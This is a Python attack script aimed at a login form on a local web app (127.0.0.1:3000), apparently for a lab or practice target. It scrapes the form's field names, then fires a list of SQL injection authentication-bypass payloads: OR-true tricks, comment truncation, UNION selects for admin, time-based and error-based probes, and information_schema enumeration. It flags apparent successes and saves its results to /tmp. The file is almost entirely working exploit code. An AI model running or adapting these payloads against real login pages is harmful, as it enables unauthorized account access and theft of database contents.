import requests
import re
from requests.exceptions import RequestException
import time

def fetch_page(url):
    try:
        response = requests.get(url, timeout=5)
        return response
    except Exception as e:
        print(f"Error fetching {url}: {e}")
        return None

def test_login(payload_user, payload_pass):
    login_url = "http://127.0.0.1:3000/login"
    data = {
        'username': payload_user,
        'password': payload_pass
    }
    try:
        response = requests.post(login_url, data=data, allow_redirects=False, timeout=5)
        return {
            'status': response.status_code,
            'length': len(response.text),
            'is_redirect': response.is_redirect,
            'content': response.text[:500],
            'cookies': dict(response.cookies),
            'headers': dict(response.headers)
        }
    except Exception as e:
        return {'error': str(e)}

def analyze_login_page():
    print("=" * 60)
    print("STEP 1: Analyzing login page structure")
    print("=" * 60)
    
    response = fetch_page("http://127.0.0.1:3000/login")
    if not response:
        return None
    
    html = response.text
    print(f"Status Code: {response.status_code}")
    print(f"Content-Type: {response.headers.get('Content-Type', 'unknown')}")
    print(f"Response Length: {len(html)} bytes")
    print()
    
    # Save page for inspection
    with open('/tmp/login_page_analysis.html', 'w') as f:
        f.write(html)
    print("[*] Login page saved to /tmp/login_page_analysis.html")
    print()
    
    # Look for form elements and field names
    print("Looking for form inputs...")
    input_patterns = [
        r'<input[^>]*name=["\']([a-zA-Z0-9_-]+)["\'][^>]*/?>',
        r'<input[^>]*value=["\']login["\'][^>]*name=["\']([a-zA-Z0-9_-]+)["\'][^>]*>',
        r'id=["\'](username|password|user|pass|email|login)["\']',
        r'name=["\']([^"\']+)["\']' # Generic catch
    ]
    
    found_fields = set()
    for pattern in input_patterns:
        matches = re.findall(pattern, html, re.IGNORECASE)
        for m in matches:
            if m not in ['submit', 'login']:  # Filter common buttons
                found_fields.add(m)
    
    print(f"Potential field names: {found_fields or 'None detected - will test common names'}")
    print()
    
    # Check if it might be JSON API
    if '""' in html or 'api' in html.lower() or 'json' in response.headers.get('Content-Type', '').lower():
        print("[!] Page might use JSON/Ajax - checking for API endpoints")
        api_pattern = r'["\'](https?://[^"\']*/api[^"\']*)["\']'
        api_endpoints = re.findall(api_pattern, html, re.IGNORECASE)
        if api_endpoints:
            print(f"Potential API endpoints: {api_endpoints[:5]}")
    
    # Check for admin-specific content
    admin_keywords = ['admin', 'administrator', 'dashboard', 'welcome']
    found_admin = [k for k in admin_keywords if k.lower() in html.lower()]
    if found_admin:
        print(f"[!] Admin-related keywords on login page: {found_admin}")
    
    return response

def test_sqli_payloads():
    print("=" * 60)
    print("STEP 2: SQL Injection Authentication Bypass Tests")
    print("=" * 60)
    print()
    
    # Common field name combinations
    field_combos = [
        ('username', 'password'),
        ('user', 'pass'),
        ('email', 'password'),
        ('u', 'p'),
        ('login', 'pwd'),
    ]
    
    # SQL injection payloads to test
    sqli_payloads = [
        # Basic OR TRUE bypasses
        ("admin' or '1'='1", "x", "or 1=1 - basic"),
        ("admin' --", "", "comment out password"),
        ("admin' #", "", "hash comment"),
        ("' or 1=1--", "", "classic bypass 1"),
        ("' or '1'='1", "", "classic bypass 2"),
        ("a'b'c", "", "quote confusion"),
        
        # Targeting admin role
        ("admin' union select * from users where role='admin'--", "x", "union admin"),
        ("' and 1=1--", "", "boolean true"),
        
        # Time-based blind
        ("' or sleep(2)--", "", "time based"),
        
        # Error-based
        ("' and 1=cast((select version()) as int)--", "", "error version"),
        
        # Hex/encoding bypasses
        ("%61dmin'", "", "hex admin"),
    ]
    
    results = []
    success_count = 0
    
    for sqli_user, sqli_pass, desc in sqli_payloads:
        # Try with different field combinations
        for user_field, pass_field in field_combos[:2]:  # Limit to top 2 combos
            data = {user_field: sqli_user, pass_field: sqli_pass}
            
            login_url = "http://127.0.0.1:3000/login"
            try:
                response = requests.post(login_url, data=data, allow_redirects=True, timeout=5)
                
                result = {
                    'payload': desc,
                    'user_input': sqli_user[:20] + ('...' if len(sqli_user) > 20 else ''),
                    'pass_input': sqli_pass[:10] + ('...' if len(sqli_pass) > 10 else ''),
                    'status_code': response.status_code,
                    'response_length': len(response.text),
                    'is_redirect': response.is_redirect,
                    'final_url': response.url,
                    'has_admin': 'admin' in response.text.lower() or 'dashboard' in response.text.lower(),
                    'has_welcome': 'welcome' in response.text.lower(),
                    'cookies_set': len(response.cookies) > 0
                }
                
                results.append(result)
                
                # Check for indicators of success
                success_indicators = []
                if response.is_redirect:
                    success_indicators.append('REDIRECT')
                if result['has_admin']:
                    success_indicators.append('ADMIN_KEYWORD')
                if result['has_welcome']:
                    success_indicators.append('WELCOME_MSG')
                if 'dashboard' in response.url.lower():
                    success_indicators.append('DASHBOARD_URL')
                
                status_str = f"[{result['status_code']}] Len:{result['response_length']}"
                if success_indicators:
                    print(f"[+] {desc}: {status_str} -> {' | '.join(success_indicators)}")
                    result['success_indicators'] = success_indicators
                    success_count += 1
                else:
                    print(f"[ ] {desc}: {status_str}")
                
            except Exception as e:
                print(f"[!] Error testing {desc}: {str(e)[:50]}")
        
        # Don't spam - add small delay
        if success_count > 2:  # Found multiple successes, stop early
            break
    
    print()
    return results, success_count

def find_admin_credentials(results):
    print("=" * 60)
    print("STEP 3: Attempting to extract admin credentials")
    print("=" * 60)
    print()
    
    if not results:
        print("No previous test results to analyze")
        return
    
    # Check for any successful attempts
    successes = [r for r in results if 'success_indicators' in r]
    if successes:
        print(f"Found {len(successes)} potentially successful injection(s)!")
        for i, s in enumerate(successes[:3]):
            print(f"  #{i+1}: {s['payload']} - Status: {s['status_code']}, Indicators: {s['success_indicators']}")
    else:
        print("No clear successes found. Testing alternative approaches...")
    
    # Try to enumerate database structure if possible
    enumeration_payloads = [
        ("' and extractvalue(1, concat(0x7e, version()))--", "x", "mysql version"),
        ("' and 1 in (select table_name from information_schema.tables where table_name='users')--", "x", "table check"),
    ]
    
    for payload, passwd, desc in enumeration_payloads:
        try:
            response = requests.post("http://127.0.0.1:3000/login",
                                  data={'username': payload, 'password': passwd},
                                  timeout=5)
            if len(response.text) > 5000:  # Error page often larger
                print(f"[!] {desc}: Large response ({len(response.text)} bytes) - might contain DB info")
                # Save for inspection
                with open(f'/tmp/{desc.replace(" ", "_")}.txt', 'w') as f:
                    f.write(response.text)
        except Exception as e:
            pass

def main():
    print("Web Application SQL Injection Testing")
    print("Target: http://127.0.0.1:3000/login")
    print()
    
    # Step 1: Analyze page
    analyze_login_page()
    
    # Step 2: Test payloads
    results, success_count = test_sqli_payloads()
    
    # Step 3: Try enumeration if needed
    find_admin_credentials(results)
    
    print("=" * 60)
    print("SUMMARY")
    print("=" * 60)
    print(f"Total payloads tested: {len(results)}")
    print(f"Potential successes: {success_count}")
    print()
    
    # Save findings summary
    with open('/tmp/sqli_findings_summary.txt', 'w') as f:
        f.write("SQL Injection Testing Summary\n")
        f.write("="*40 + "\n")
        f.write(f"Target: http://127.0.0.1:3000/login\n")
        f.write(f"Date: {time.strftime('%Y-%m-%d %H:%M:%S')}\n\n")
        f.write(f"Payloads Tested: {len(results)}\n")
        f.write(f"Successes Found: {success_count}\n\n")
        for r in results:
            if 'success_indicators' in r:
                f.write(f"SUCCESS - {r['payload']}\n")
                f.write(f"  Status: {r['status_code']}, Length: {r['response_length']}\n")
                f.write(f"  Indicators: {r['success_indicators']}\n\n")
    
    print("[*] Summary saved to /tmp/sqli_findings_summary.txt")

if __name__ == "__main__":
    main()
